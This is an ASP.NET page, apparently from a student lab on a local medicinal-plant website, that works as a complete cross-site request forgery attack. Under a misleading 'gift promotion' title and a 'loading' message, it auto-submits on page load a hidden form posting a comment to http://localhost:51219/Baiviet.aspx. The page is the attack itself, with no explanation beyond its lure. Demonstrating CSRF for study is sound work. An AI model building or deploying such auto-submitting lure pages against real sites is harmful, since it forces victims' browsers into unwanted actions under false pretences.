<%@ Page Language="C#" AutoEventWireup="true" CodeBehind="Acctack_CSRF.aspx.cs" Inherits="Website_Thongtincaythuocnam.Acctack.Acctack_CSRF" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head id="Head1" runat="server">
     <title>Khuyến mãi tặng quà</title>
    <link href="act_CSRF.css" rel="stylesheet" />
</head>
<body onload="document.forms[0].submit();">
  <h1>Đang tải...</h1>

  <form action="http://localhost:51219/Baiviet.aspx" method="post">
  <input type="hidden" name="__VIEWSTATE" value="" />
  <input type="hidden" name="__VIEWSTATEGENERATOR" value="" />
  <input type="hidden" name="__EVENTVALIDATION" value="" />

  
      
      
  <input type="hidden" name="txtcomment" value="Tấn công CSRF thành công! quá " />
  <input type="hidden" name="btnBinhLuan" value="Gửi nhận xét" />
  <input type="submit" value="Gửi CSRF" />
</form>


</body>
</html>